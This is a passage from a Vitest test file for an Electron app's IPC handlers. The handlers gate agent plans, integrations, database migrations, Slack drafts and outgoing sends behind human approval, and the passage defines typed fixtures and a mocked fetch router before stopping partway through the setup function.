// @vitest-environment node
import type { BaseWindow, MessageBoxOptions, WebContents } from "electron";
import { describe, expect, it, vi } from "vitest";
import type { components } from "../api/schema";
import {
	LADO_PRESENCE_ACCEPT_COMPLETION_CHANNEL,
	LADO_PRESENCE_ADOPT_SETUP_CHANNEL,
	LADO_PRESENCE_APPLY_DB_CHANGES_CHANNEL,
	LADO_PRESENCE_APPROVE_BUNDLE_CHANNEL,
	LADO_PRESENCE_APPROVE_INTEGRATION_CHANNEL,
	LADO_PRESENCE_APPROVE_PLAN_CHANNEL,
	LADO_PRESENCE_APPROVE_SLACK_DRAFT_CHANNEL,
	LADO_PRESENCE_APPROVE_SEND_PERMIT_CHANNEL,
	LADO_PRESENCE_CHANGE_AUTOMATION_ACCESS_CHANNEL,
	LADO_PRESENCE_CHANGE_AUTOMATION_ALLOWANCES_CHANNEL,
	LADO_PRESENCE_CHANGE_BROWSER_ROLES_CHANNEL,
	LADO_PRESENCE_CHANGE_CLAUDE_CHROME_CHANNEL,
	LADO_PRESENCE_CHANGE_CONNECTOR_ACCESS_CHANNEL,
	LADO_PRESENCE_CHANGE_COMPLETION_SETTINGS_CHANNEL,
	LADO_PRESENCE_CHANGE_DB_CHANGES_CHANNEL,
	LADO_PRESENCE_CHANGE_PROJECT_CHECKS_CHANNEL,
	LADO_PRESENCE_CHANGE_ROUTINE_SETTINGS_CHANNEL,
	LADO_PRESENCE_CHANGE_RULE_CHANNEL,
	LADO_PRESENCE_CHANGE_SETUP_CHANNEL,
	LADO_PRESENCE_RESTORE_SETUP_CHANNEL,
	LADO_PRESENCE_REVERT_REPO_SPLIT_CHANNEL,
	LADO_PRESENCE_SET_LADO_MODE_CHANNEL,
	LADO_PRESENCE_SPLIT_REPO_SETUP_CHANNEL,
	type LadoPresenceAcceptCompletionResult,
	type LadoPresenceAdoptSetupResult,
	type LadoPresenceApplyDbChangesResult,
	type LadoPresenceApproval,
	type LadoCeilingMode,
	type LadoPresenceApproveBundleResult,
	type LadoPresenceApproveResult,
	type LadoPresenceAutomationAccess,
	type LadoPresenceAutomationAccessResult,
	type LadoPresenceAutomationAllowancesResult,
	type LadoPresenceBrowserRoles,
	type LadoPresenceBrowserRolesResult,
	type LadoPresenceChecksResult,
	type LadoPresenceClaudeChromeResult,
	type LadoPresenceCompletionCheck,
	type LadoPresenceCompletionSettings,
	type LadoPresenceCompletionSettingsResult,
	type LadoPresenceConnectorAccess,
	type LadoPresenceConnectorAccessResult,
	type LadoPresenceDbChangeRun,
	type LadoPresenceDbChangeSettings,
	type LadoPresenceDbChangesResult,
	type LadoPresenceIntegration,
	type LadoPresenceIntegrationResult,
	type LadoPresenceModeResult,
	type LadoPresenceProjectSettings,
	type LadoPresenceRestoreSetupResult,
	type LadoPresenceRule,
	type LadoPresenceRuleChangeResult,
	type LadoPresenceSetupChangeResult,
	type LadoPresenceRepoSplit,
	type LadoPresenceRepoSplitEntry,
	type LadoPresenceRevertRepoSplitResult,
	type LadoPresenceRoutineSettings,
	type LadoPresenceRoutineSettingsResult,
	type LadoPresenceSetupEntry,
	type LadoPresenceSlackDraft,
	type LadoPresenceSlackDraftResult,
	type LadoPresenceSendPermit,
	type LadoPresenceSendPermitResult,
	type LadoPresenceSplitRepoSetupResult,
} from "../shared/lado-presence";
import { APP_LOCALES, type AppLocale } from "../shared/ui-locale";
import {
	BUNDLE_LINE_COLUMNS,
	displayColumns,
	LADO_PRESENCE_HEADER,
	ladoPresenceKey,
	registerLadoPresenceIpc,
	signLadoPresence,
	type LadoPresenceDeps,
} from "./lado-presence";
import { trayCatalogs } from "./tray-catalog.generated";

const SHA = "a".repeat(64);
const POLICY_SHA = "c".repeat(64);
const BASE = "http://127.0.0.1:3001";
const CEILING = "agent.permission.ceiling";
// What setup's clock and random bytes give every proof.
const NONCE = "AAAAAAAAAAAAAAAAAAAAAA";
const EXPIRES = 1792400000;
// backend/internal/service/ladopresence TestSignMatchesTheDesktopApp pins the
// same vector, so the two signers cannot drift apart.
const VECTOR = "v1.AAAAAAAAAAAAAAAAAAAAAA.1792400000.eh5sJcCnuuZHmMIBJ7sPF9UVbNtH_31e7ODo_8twalk";
const VECTOR_BODY = `{"sha256":"${SHA}"}`;

type PlanOverrides = { valid?: boolean; latest?: boolean; title?: string };

function planResponse(overrides: PlanOverrides = {}): components["schemas"]["LadoPlanResponse"] {
	return {
		approved: false,
		content: "---\ntask: lado-task-1\n---\n",
		latest: overrides.latest ?? true,
		plan: { acceptanceCriteria: [], affectedPaths: [], body: "", changeKinds: [], reviewRequired: false, steps: [], testCommands: [], parts: [], integrationSteps: [], warnings: [] },
		revision: {
			createdAt: "2026-10-20T00:00:00Z",
			id: "lado-plan-1",
			issueSnapshotSha256: "b".repeat(64),
			number: 3,
			problems: [],
			requestId: "lado-request-1",
			sha256: SHA,
			source: "agent",
			taskId: "lado-task-1",
			valid: overrides.valid ?? true,
		},
		task: {
			createdAt: "2026-10-20T00:00:00Z",
			id: "lado-task-1",
			issue: {
				number: 12,
				observedAt: "2026-10-20T00:00:00Z",
				ref: "github:acme/demo#12",
				state: "open",
				title: overrides.title ?? "Fix the flaky login test",
				url: "https://github.com/acme/demo/issues/12",
			},
			plan: { requestPending: false },
			projectId: "demo",
			repository: "github:acme/demo",
			state: "planned",
		},
	};
}

type EffectiveOverrides = Partial<components["schemas"]["LadoEffectiveResponse"]>;

function effectiveRule(ruleId: string, on: boolean, isProtected = false): components["schemas"]["LadoEffectiveRuleResponse"] {
	return {
		builtin: true,
		category: "workflow",
		enforcement: ["workflow_gate"],
		global: on ? "on" : "off",
		name: ruleId,
		on,
		project: "inherit",
		protected: isProtected,
		ruleId,
		source: { scope: "global", scopeId: "", state: on ? "on" : "off" },
		strength: "prevents",
		task: "inherit",
		version: 1,
	};
}

function effectiveResponse(overrides: EffectiveOverrides = {}): components["schemas"]["LadoEffectiveResponse"] {
	return {
		agent: {
			harness: "claude-code",
			model: "",
			effort: "",
			source: "worker",
			stages: {
				integration: { harness: "claude-code", model: "", effort: "", source: "execution_stage" },
				resolve: { harness: "claude-code", model: "", effort: "", source: "execution_stage" },
				partReview: { harness: "claude-code", model: "", effort: "", source: "execution_stage" },
				boundaryReview: { harness: "", model: "", effort: "", source: "reviewer" },
			},
		},
		aoRules: [],
		blocking: false,
		capabilities: [],
		permissionCeiling: "auto",
		permissionMode: "auto",
		problems: [],
		projectId: "demo",
		prompt: "",
		rules: [
			effectiveRule("plan.approval.required", true, true),
			effectiveRule(CEILING, true, true),
			effectiveRule("git.commit.message.korean", false),
		],
		snapshotSha256: POLICY_SHA,
		taskId: "lado-task-1",
		setup: { items: [], aoSystemSha256: "", conflicts: [], accepted: [] },
		compactApplies: true,
		compactWindow: 200_000,
		compactWarnings: [],
		...overrides,
	};
}

function ceilingRule(overrides: Partial<LadoPresenceRule> = {}): LadoPresenceRule {
	return {
		archived: false,
		builtin: true,
		category: "tools",
		ceiling: { mode: "auto" },
		conflictsWith: [],
		createdAt: "2026-10-20T00:00:00Z",
		enforcement: ["tool_policy"],
		global: "on",
		id: CEILING,
		instruction: "",
		name: "Permission ceiling",
		overrides: [],
		protected: true,
		sha256: "d".repeat(64),
		strength: "prevents",
		updatedAt: "2026-10-21T00:00:00Z",
		version: 2,
		versionId: "lado-rule-version-2",
		...overrides,
	};
}

const changedCeiling = ceilingRule({ ceiling: { mode: "bypass-permissions" }, version: 3, versionId: "lado-rule-version-3" });

// The hash the daemon gives a project without check commands.
const NO_COMMANDS_SHA = "4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945";

function settingsResponse(ladoMode = true): LadoPresenceProjectSettings {
	return { projectId: "demo", ladoMode, maxConcurrent: 1, checkCommands: [], checkCommandsSha256: NO_COMMANDS_SHA, checkTimeoutMinutes: 30, overlapWait: true, overlapIgnore: [], overlapIgnoreIsDefault: true, reviewStart: "with_checks", orchestratorAutoClear: { enabled: true, idleMinutes: 60, contextTokens: 80000 }, browserRoles: { single: true, part: true, integration: true } };
}

function projectResponse(name = "Demo app"): components["schemas"]["ProjectGetResponse"] {
	return {
		status: "ok",
		project: {
			defaultBranch: "main",
			folderMissing: false,
			id: "demo",
			kind: "single_repo",
			name,
			path: "/home/dev/demo",
			repo: "acme/demo",
		},
	};
}

const approval: LadoPresenceApproval = {
	approvedAt: "2026-10-20T00:01:00Z",
	id: "lado-approval-1",
	revisionId: "lado-plan-1",
	sha256: SHA,
	taskId: "lado-task-1",
};

function json(status: number, body: unknown): Response {
	return new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
}

// LADO fork: local setup's adoption, restore and changes (step 7).
const PLAN_SHA = "e".repeat(64);
const CHANGE_SHA = "7".repeat(64);
const DRIFT_SHA = "d".repeat(64);
const UNREADABLE = "LADO_PRESENCE_ANSWER_UNREADABLE";
const setupEntries: LadoPresenceSetupEntry[] = [
	{ tool: "claude-code", kind: "skill", name: "review", action: "move" },
	{ tool: "claude-code", kind: "setting", name: "hooks", action: "move" },
	{ tool: "codex", kind: "mcp_server", name: "search", action: "move" },
	{ tool: "claude-code", kind: "setting", name: "theme", action: "keep" },
];

type AdoptResponse = components["schemas"]["LadoSetupAdoptResponse"];
type PreviewOverrides = Partial<AdoptResponse["preview"]>;

function adoptionPreview(overrides: PreviewOverrides = {}, entries = setupEntries): AdoptResponse {
	return {
		adoptionId: "",
		applied: false,
		items: [],
		state: "",
		verification: [],
		warnings: [],
		preview: {
			conflicts: [],
			// The daemon sorts the entries by tool, kind and name.
			entries: [...entries]
				.sort((a, b) => `${a.tool}/${a.kind}/${a.name}`.localeCompare(`${b.tool}/${b.kind}/${b.name}`))
				.map((entry) => ({
					...entry,
					delivery: entry.action === "move" ? (entry.tool === "codex" ? "overlay" : "home") : "",
					keptInPlace: [],
					managedPath: entry.action === "move" ? `/state/lado/harness/${entry.tool}/${entry.name}` : "",
					originPath: `/home/dev/.claude/${entry.name}`,
					sha256: "f".repeat(64),
					size: 12,
				})),
			os: "linux",
			planSha256: PLAN_SHA,
			preconditions: { ok: true, os: "linux", processes: [], processesIgnored: false, sessions: [], unverified: [] },
			rewrites: [],
			warnings: ["LADO_SETUP_DIRECT_USE_STOPS"],
			...overrides,
		},
	};
}

const adopted: AdoptResponse = { ...adoptionPreview(), adoptionId: "adoption-1", applied: true, state: "completed" };

function setupItem(overrides: Partial<components["schemas"]["LadoSetupItemResponse"]> = {}): components["schemas"]["LadoSetupItemResponse"] {
	return {
		adoptionId: "adoption-1",
		createdAt: "2026-10-26T00:00:00Z",
		id: "item-1",
		kind: "mcp_server",
		live: true,
		name: "search",
		originPath: "/home/dev/.claude.json#mcpServers.search",
		projectId: "",
		tool: "claude-code",
		...overrides,
	};
}

type Preconditions = components["schemas"]["LadoSetupPreconditionsResponse"];
const nothingRunning: Preconditions = { ok: true, os: "linux", processes: [], processesIgnored: false, sessions: [], unverified: [] };

function adoptionDetail(
	overrides: Partial<components["schemas"]["LadoSetupAdoptionResponse"]> = {},
	backupReadable = true,
	preconditions: Preconditions | undefined = nothingRunning,
): components["schemas"]["LadoSetupAdoptionDetailResponse"] {
	return {
		adoption: {
			actor: "human",
			createdAt: "2026-10-26T00:00:00Z",
			errorMessage: "",
			id: "adoption-1",
			itemCount: 3,
			manifestSha256: "b".repeat(64),
			os: "linux",
			planSha256: PLAN_SHA,
			state: "completed",
			...overrides,
		},
		backup: [],
		backupReadable,
		items: [setupItem(), setupItem({ id: "item-2", kind: "skill", name: "review" }), setupItem({ id: "item-3", kind: "setting", name: "hooks" })],
		...(preconditions ? { preconditions } : {}),
	};
}

const restored: components["schemas"]["LadoSetupRestoreResponse"] = {
	adoptionId: "adoption-1",
	applied: true,
	report: { entries: [] },
	restoredAt: "2026-10-26T01:00:00Z",
	warnings: [],
};

type ChangeResponse = components["schemas"]["LadoSetupChangeResponse"];

function changePreview(overrides: Partial<ChangeResponse> = {}): ChangeResponse {
	return {
		actor: "",
		applied: false,
		changeSha256: CHANGE_SHA,
		conflictsAdded: [],
		conflictsRemoved: [],
		impact: { projects: [], tasks: [] },
		item: setupItem({ adoptionId: "", id: "", originPath: "" }),
		needsPresence: true,
		op: "create",
		pins: 0,
		warnings: [],
		...overrides,
	};
}

// The item as it resolves in a project or task, from LadoSetupItemListResponse.
function scopeItem(overrides: Partial<components["schemas"]["LadoSetupItemStateResponse"]> = {}): components["schemas"]["LadoSetupItemStateResponse"] {
	return {
		global: "on",
		installedSha256: "",
		itemId: "item-1",
		kind: "mcp_server",
		name: "search",
		on: true,
		project: "force_off",
		sha256: "f".repeat(64),
		source: { scope: "project", scopeId: "demo", state: "force_off" },
		task: "inherit",
		tool: "claude-code",
		version: 1,
		versionId: "version-1",
		...overrides,
	};
}

// LADO fork: verification and the integration approval (step 8).
const HEAD = "1234567890abcdef1234567890abcdef12345678";
const VERIFY_SHA = "9".repeat(64);
const PR_URL = "https://github.com/acme/demo/pull/7";
const PATHS_RULE = "paths.protected";
type ExecutionResponse = components["schemas"]["LadoExecutionResponse"];
type VerifyItem = components["schemas"]["LadoVerifyItemResponse"];

function executionResponse(overrides: Partial<ExecutionResponse> = {}): ExecutionResponse {
	return {
		attempt: 1,
		base: { dispatchSha: "f".repeat(40) },
		plan: { approvedAt: "2026-10-27T00:00:00Z", number: 3, revisionId: "lado-plan-1", sha256: SHA },
		pr: { closed: false, headSha: HEAD, merged: false, number: 7, targetBranch: "main", title: "fix: 로그인 테스트", url: PR_URL },
		sessionEnded: false,
		sessionId: "demo-7",
		state: "integration_pending",
		snapshot: {
			agent: "claude-code",
			permissionCeiling: "auto",
			permissionMode: "auto",
			prompt: "",
			rules: [],
			setup: [],
			sha256: POLICY_SHA,
			stages: { integration: { model: "", effort: "" }, resolve: { model: "", effort: "" }, partReview: { model: "", effort: "" }, boundaryReview: { harness: "", model: "", effort: "" } },
		},
		startedAt: "2026-10-27T00:00:00Z",
		task: { id: "lado-task-1", issueRef: "github:acme/demo#12", issueUrl: "https://github.com/acme/demo/issues/12", title: "Fix the flaky login test" },
		...overrides,
	};
}

// What needs confirming: an unclear commit, paths outside the plan and an
// unprotected base branch; review and evidence only inform.
const confirmItems: VerifyItem[] = [
	{ kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } },
	{ kind: "commands", outcome: "pass", details: { runs: [] } },
	{
		kind: "commit_messages",
		outcome: "confirm",
		code: "commit_messages_unclear",
		details: {
			commits: [
				{ sha: "abcdef1234567890abcdef1234567890abcdef12", subject: "update", result: "unclear" },
				{ sha: "bcdef1234567890abcdef1234567890abcdef123", subject: "로그인 테스트 고침", result: "ok" },
			],
			prTitle: { text: "fix: 로그인 테스트", result: "ok" },
		},
	},
	{
		kind: "paths",
		outcome: "confirm",
		code: "outside_plan",
		details: { protected: [], outsidePlan: ["docs/a.md", "docs/b.md", "src/c.ts", "src/d.ts"], outsideCount: 4 },
	},
	{ kind: "base_branch", outcome: "pass", code: "no_local_branch", details: { branch: "main", remote: "origin", moved: [], alreadyOnBase: false } },
	{
		kind: "protection",
		outcome: "confirm",
		code: "unprotected",
		details: { provider: "github", repo: "acme/demo", branch: "main", missing: ["pull_request", "required_status_checks:lado/integration"] },
	},
	{ kind: "review", outcome: "info", code: "not_required", details: {} },
	{ kind: "evidence", outcome: "info", details: { criteria: [] } },
];
const confirmCodes = ["commit_messages_unclear", "outside_plan", "unprotected"];

type IntegrationOverrides = { outcome?: "pass" | "wait" | "fail" | "confirm"; items?: VerifyItem[]; confirm?: string[]; headSha?: string };

function integrationPreview(overrides: IntegrationOverrides = {}): LadoPresenceIntegration {
	return {
		confirm: overrides.confirm ?? confirmCodes,
		verification: {
			computedAt: "2026-10-27T00:05:00Z",
			evidence: [],
			headSha: overrides.headSha ?? HEAD,
			items: overrides.items ?? confirmItems,
			outcome: overrides.outcome ?? "confirm",
			prUrl: PR_URL,
			sha256: VERIFY_SHA,
		},
		verificationSha256: VERIFY_SHA,
	};
}

const integrationApproved: LadoPresenceIntegration = {
	...integrationPreview(),
	approval: {
		acknowledged: confirmCodes,
		actor: "human",
		approvedAt: "2026-10-27T00:06:00Z",
		headSha: HEAD,
		id: "lado-integration-1",
		targetBranch: "main",
		statusAttempts: 1,
		statusPostedAt: "2026-10-27T00:06:01Z",
		statusState: "posted",
		verificationSha256: VERIFY_SHA,
	},
};

function pathsRule(globs: string[], overrides: Partial<LadoPresenceRule> = {}): LadoPresenceRule {
	return ceilingRule({
		category: "git",
		ceiling: undefined,
		enforcement: ["validator", "prompt"],
		id: PATHS_RULE,
		name: "Protected paths",
		paths: { globs },
		version: 1,
		versionId: "lado-rule-version-paths-1",
		...overrides,
	});
}

// LADO fork: production database changes tied to the integration approval (#97).
type DbRepoSettings = components["schemas"]["LadoDBChangeRepoSettingsResponse"];
type DbPR = components["schemas"]["LadoDBChangePRResponse"];
type DbFile = components["schemas"]["LadoDBChangeFileResponse"];
const DB_SETTINGS_SHA = "d".repeat(64);
const BLOB_A = "a1".repeat(20);
const BLOB_B = "b2".repeat(20);
const BLOB_C = "c3".repeat(20);

function dbRepo(overrides: Partial<DbRepoSettings> = {}): DbRepoSettings {
	return {
		repo: "",
		name: "demo",
		enabled: true,
		paths: ["scripts/migrations/*.sql"],
		command: 'psql "$LADO_DB_DSN" -v ON_ERROR_STOP=1 -f {file}',
		timeoutMinutes: 0,
		secretNames: ["LADO_DB_DSN"],
		storedSecretNames: ["LADO_DB_DSN"],
		baselineCommit: "f".repeat(40),
		enabledAt: "2026-11-01T00:00:00Z",
		updatedAt: "2026-11-01T00:00:00Z",
		sha256: DB_SETTINGS_SHA,
		...overrides,
	};
}

function dbSettingsResponse(repositories: DbRepoSettings[] = [dbRepo()]): LadoPresenceDbChangeSettings {
	return { projectId: "demo", repositories, sha256: "e".repeat(64) };
}

function dbFile(path: string, blobSha: string, overrides: Partial<DbFile> = {}): DbFile {
	return { path, blobSha, phase: "pre_merge", status: "pending", attempts: 0, ...overrides };
}

function dbRun(overrides: Partial<LadoPresenceDbChangeRun> = {}): LadoPresenceDbChangeRun {
	return {
		id: "lado-db-run-1",
		repo: "",
		sessionId: "demo-7",
		taskId: "lado-task-1",
		prUrl: PR_URL,
		headSha: HEAD,
		kind: "pre_merge",
		trigger: "approval",
		state: "failed",
		attempts: 1,
		createdAt: "2026-11-02T00:00:00Z",
		updatedAt: "2026-11-02T00:00:00Z",
		...overrides,
	};
}

function dbPR(overrides: Partial<DbPR> = {}): DbPR {
	return {
		prUrl: PR_URL,
		headSha: HEAD,
		repo: "",
		files: [
			dbFile("scripts/migrations/001_users.sql", BLOB_A, { status: "applied", attempts: 1, appliedAt: "2026-11-02T00:00:00Z" }),
			dbFile("scripts/migrations/002_orders.sql", BLOB_B, { status: "failed", attempts: 1, lastMessage: "exit 3" }),
			dbFile("scripts/migrations/003_drop.sql", BLOB_C, { phase: "after_deploy" }),
		],
		modified: [],
		runs: [dbRun()],
		...overrides,
	};
}

function dbExecution(prs: DbPR[] = [dbPR()]): components["schemas"]["LadoDBChangeExecutionResponse"] {
	return { sessionId: "demo-7", taskId: "lado-task-1", prs };
}

// LADO fork: the task view main reads to accept the issue's changes (#134).
// issueSnapshotSha256 and issueChanges are the fields the daemon adds then;
// the view is built loosely so this test does not lean on the generated types.
const ISSUE_SHA = "9".repeat(64);

function issueComment(id: string) {
	return { id, author: "dev", createdAt: "2026-12-09T00:00:00Z", body: "note", url: `https://github.com/acme/demo/issues/12#issuecomment-${id}` };
}

function taskView(overrides: Record<string, unknown> = {}): Record<string, unknown> {
	return {
		task: planResponse().task,
		comments: [],
		issueChangedSincePlan: true,
		issueSnapshotSha256: ISSUE_SHA,
		issueChanges: {
			titleChanged: false,
			bodyChanged: true,
			plannedBody: "old body",
			commentsAdded: [issueComment("1"), issueComment("2")],
			commentsEdited: [{ ...issueComment("3"), plannedBody: "before" }],
			commentsRemoved: [],
		},
		history: { revisions: [], approvals: [], requests: [] },
		...overrides,
	};
}

type Route = () => Response | Promise<Response>;
type Routes = {
	plan?: Route;
	task?: Route;
	effective?: Route;
	approve?: Route;
	rule?: Route;
	patch?: Route;
	settings?: Route;
	project?: Route;
	put?: Route;
	adoptPreview?: Route;
	adopt?: Route;
	adoption?: Route;
	restore?: Route;
	changePreview?: Route;
	change?: Route;
	scopeItems?: Route;
	execution?: Route;
	integrationPreview?: Route;
	integration?: Route;
	chrome?: Route;
	chromePut?: Route;
	dbSettings?: Route;
	dbSettingsPut?: Route;
	dbChanges?: Route;
	dbFile?: (url: URL) => Response | Promise<Response>;
	dbApply?: Route;
	automationAccess?: Route;
	automationAllowances?: Route;
	automationAccessPut?: Route;
	completionChecks?: Route;
	completionAccept?: Route;
	completionSettings?: Route;
	completionSettingsPut?: Route;
	routineSettings?: Route;
	routineSettingsPut?: Route;
	connectorAccess?: Route;
	connectorAccessPut?: Route;
	slackDraft?: Route;
	slackDraftApprove?: Route;
	sendPermit?: Route;
	sendPermitApprove?: Route;
	skillUse?: Route;
};

// A completion check as the task's checks list it (#122).
function completionCheckView(overrides: Partial<LadoPresenceCompletionCheck> & Record<string, unknown> = {}): LadoPresenceCompletionCheck {
	return {
		id: "lado-completion-1",
		taskId: "lado-task-1",
		mode: "enforce",
		state: "incomplete",
		role: "single",
		missing: [
			{ id: "S3", reason: "The settings card was not added." },
			{ id: "T2", reason: "The done note shows no vitest run." },
		],
		escalation: "",
		heads: { "": HEAD },
		...overrides,
	} as LadoPresenceCompletionCheck;
}

function completionSettingsView(overrides: Partial<LadoPresenceCompletionSettings> = {}): LadoPresenceCompletionSettings {
	return { mode: "observe", parts: false, maxChecks: 5, modeSince: "2026-12-01T00:00:00Z", ...overrides };
}

// A project's automatic approval settings as the daemon shows them (#196).
function routineSettingsView(overrides: Partial<LadoPresenceRoutineSettings> = {}): LadoPresenceRoutineSettings {
	return { projectId: "demo", disabled: false, extraCommands: ["./gradlew test"], sha256: "a".repeat(64), ...overrides };
}

// A connector's access as the daemon shows it (#253): a Slack connector
// signed in to Acme that only orchestrators get.
const SLACK_IDENTITY = { teamId: "T0001", teamName: "Acme", userId: "U0001", userName: "dev" };
function connectorAccessView(overrides: Partial<LadoPresenceConnectorAccess> = {}): LadoPresenceConnectorAccess {
	return {
		connectorId: "conn-1",
		name: "Slack",
		receivers: "orchestrator",
		slack: true,
		identity: SLACK_IDENTITY,
		channels: { demo: [{ id: "C0123ABC", name: "partner" }, { id: "C0999XYZ", name: "old" }] },
		blocked: [],
		sha256: "a".repeat(64),
		...overrides,
	};
}

// A Slack draft an orchestrator made, waiting for the human (#253).
const DRAFT_ID = "draft_0123456789abcdef01234567";
const DRAFT_SHA = "5".repeat(64);
function slackDraftView(overrides: Partial<LadoPresenceSlackDraft> = {}): LadoPresenceSlackDraft {
	return {
		id: DRAFT_ID,
		state: "pending",
		sha256: DRAFT_SHA,
		text: "Hi, the fix is in review.\nIt should ship tomorrow.",
		connectorId: "conn-1",
		connectorName: "Slack",
		sessionId: "demo-orchestrator-1",
		projectId: "demo",
		channel: { id: "C0123ABC", name: "partner" },
		thread: "1712345678.000100",
		identity: SLACK_IDENTITY,
		createdAt: "2026-12-28T00:00:00Z",
		expiresAt: "2026-12-28T00:30:00Z",
		...overrides,
	};
}

// A send the gate stopped, waiting for the human (#282).
const PERMIT_ID = "permit-1";
const PERMIT_SHA = "7".repeat(64);
type SendPermitItem = LadoPresenceSendPermit["items"][number];
function sendItemView(overrides: Partial<SendPermitItem> = {}): SendPermitItem {
	return {
		kind: "message",
		via: "browser",
		place: "mail.example.com",
		page: "Compose - Mail",
		to: "buyer@example.com",
		toKnown: true,
		content: "Subject: Your order\nBody: It ships tomorrow.",
		summary: "Send the reply to the buyer",
		used: false,
		...overrides,
	};
}
function sendPermitView(overrides: Partial<LadoPresenceSendPermit> = {}): LadoPresenceSendPermit {
	return {
		id: PERMIT_ID,
		sessionId: "demo-orchestrator-1",
		projectId: "demo",
		source: "blocked",
		status: "pending",
		sha256: PERMIT_SHA,
		items: [sendItemView()],
		createdAt: "2026-12-30T00:00:00Z",
		...overrides,
	};
}

// The daemon's access view of an automation (#135).
function automationView(overrides: Partial<LadoPresenceAutomationAccess> = {}): LadoPresenceAutomationAccess {
	return {
		automationId: "auto-1",
		name: "Morning report",
		projectId: "demo",
		ladoMode: true,
		access: "read_only",
		allowances: [],
		allowancesSha256: "d".repeat(64),
		...overrides,
	};
}

function setup(overrides: Partial<LadoPresenceDeps> = {}, routes: Routes = {}) {
	type Handler = (event: unknown, input?: unknown) => Promise<unknown>;
	const handlers = new Map<string, Handler>();
	const shell = { id: 1 } as unknown as WebContents;
	const window = { id: 2 } as unknown as BaseWindow;
	const calls: { url: string; init: RequestInit }[] = [];
	const fetch = vi.fn(async (url: string, init: RequestInit) => {
		calls.push({ url, init });
		const { pathname } = new URL(url);
		if (pathname.endsWith("/db-changes/settings")) {
			if (init.method === "GET") return routes.dbSettings ? routes.dbSettings() : json(200, dbSettingsResponse());
			return routes.dbSettingsPut ? routes.dbSettingsPut() : json(200, dbSettingsResponse([dbRepo({ sha256: "0".repeat(64) })]));
		}
		if (pathname.endsWith("/db-changes/file")) {
			if (routes.dbFile) return routes.dbFile(new URL(url));
			const blobSha = new URL(url).searchParams.get("blobSha") ?? "";
			return json(200, { path: "x.sql", blobSha, content: `-- ${blobSha.slice(0, 4)}\n\nALTER TABLE users\n  ADD COLUMN age int;\nSELECT 1;\n`, truncated: false });
		}
		if (pathname.startsWith("/api/v1/lado/send-permits/")) {
			if (init.method === "GET") return routes.sendPermit ? routes.sendPermit() : json(200, { permit: sendPermitView() });
			return routes.sendPermitApprove ? routes.sendPermitApprove() : json(200, { permit: sendPermitView({ status: "approved" }) });
		}
		if (pathname.startsWith("/api/v1/lado/connectors/slack/drafts/")) {
			if (init.method === "GET") return routes.slackDraft ? routes.slackDraft() : json(200, { draft: slackDraftView() });
			return routes.slackDraftApprove ? routes.slackDraftApprove() : json(200, { draft: slackDraftView({ state: "sending" }) });
		}
		if (pathname.startsWith("/api/v1/lado/connectors/") && pathname.endsWith("/access")) {
			if (init.method === "GET") return routes.connectorAccess ? routes.connectorAccess() : json(200, connectorAccessView());
			if (routes.connectorAccessPut) return routes.connectorAccessPut();
			const sent = JSON.parse(String(init.body)) as Pick<LadoPresenceConnectorAccess, "receivers" | "channels">;
			return json(200, connectorAccessView({ receivers: sent.receivers, channels: sent.channels, sha256: "b".repeat(64) }));
		}
		if (pathname.startsWith("/api/v1/lado/automations/")) {
			if (init.method === "GET") return routes.automationAccess ? routes.automationAccess() : json(200, automationView());
			if (pathname.endsWith("/access")) {
				if (routes.automationAccessPut) return routes.automationAccessPut();
				const sent = JSON.parse(String(init.body)) as Pick<LadoPresenceAutomationAccess, "access">;
				return json(200, automationView({ access: sent.access }));
			}
			if (routes.automationAllowances) return routes.automationAllowances();
			const sent = JSON.parse(String(init.body)) as Pick<LadoPresenceAutomationAccess, "allowances">;
			return json(200, automationView({ allowances: sent.allowances, allowancesSha256: "e".repeat(64) }));
		}
		if (pathname.startsWith("/api/v1/lado/projects/") && pathname.endsWith("/routine")) {
			if (init.method === "GET") return routes.routineSettings ? routes.routineSettings() : json(200, routineSettingsView());
			if (routes.routineSettingsPut) return routes.routineSettingsPut();
			const sent = JSON.parse(String(init.body)) as Pick<LadoPresenceRoutineSettings, "disabled" | "extraCommands">;
			return json(200, routineSettingsView({ disabled: sent.disabled, extraCommands: sent.extraCommands, sha256: "b".repeat(64) }));
		}
		if (pathname === "/api/v1/lado/completion-settings") {
			if (init.method === "GET") return routes.completionSettings ? routes.completionSettings() : json(200, completionSettingsView());
			if (routes.completionSettingsPut) return routes.completionSettingsPut();
			const sent = JSON.parse(String(init.body)) as Omit<LadoPresenceCompletionSettings, "modeSince">;
			return json(200, completionSettingsView({ ...sent, modeSince: "2026-12-16T00:00:00Z" }));
		}
		if (init.method === "GET" && pathname.endsWith("/completion-checks")) {
			return routes.completionChecks ? routes.completionChecks() : json(200, { checks: [completionCheckView({ id: "lado-completion-0", state: "complete", missing: [] }), completionCheckView()] });
		}
		if (pathname.startsWith("/api/v1/lado/completion-checks/")) {
			return routes.completionAccept ? routes.completionAccept() : json(200, completionCheckView({ state: "accepted" }));
		}
		if (pathname.endsWith("/db-changes/apply")) return routes.dbApply ? routes.dbApply() : json(200, dbRun({ state: "queued" }));
		if (pathname.endsWith("/db-changes")) return routes.dbChanges ? routes.dbChanges() : json(200, dbExecution());
		if (pathname === "/api/v1/lado/claude-chrome") {
			if (init.method === "GET") return routes.chrome ? routes.chrome() : json(200, { chatSessions: true, ladoWorkers: false });
			return routes.chromePut ? routes.chromePut() : json(200, JSON.parse(String(init.body)));
		}
		if (pathname.startsWith("/api/v1/lado/setup/")) {
			// A delete asks for its dry run in the query.
			const dryRun =
				new URL(url).searchParams.get("dryRun") === "true" ||
				(typeof init.body === "string" && init.body !== "" && JSON.parse(init.body).dryRun === true);
			if (init.method === "GET" && pathname === "/api/v1/lado/setup/items") {
				return routes.scopeItems ? routes.scopeItems() : json(200, { items: [scopeItem()] });
			}
			if (pathname === "/api/v1/lado/setup/adoptions") {
				if (dryRun) return routes.adoptPreview ? routes.adoptPreview() : json(200, adoptionPreview());
				return routes.adopt ? routes.adopt() : json(200, adopted);
			}
			if (pathname.endsWith("/restore")) return routes.restore ? routes.restore() : json(200, restored);
			if (pathname.startsWith("/api/v1/lado/setup/adoptions/")) return routes.adoption ? routes.adoption() : json(200, adoptionDetail());
			if (dryRun) return routes.changePreview ? routes.changePreview() : json(200, changePreview());
			return routes.change ? routes.change() : json(200, changePreview({ applied: true, actor: "human" }));
		}
		if (init.method === "GET" && pathname.endsWith("/skill-use")) return routes.skillUse ? routes.skillUse() : json(200, { sessions: [] });
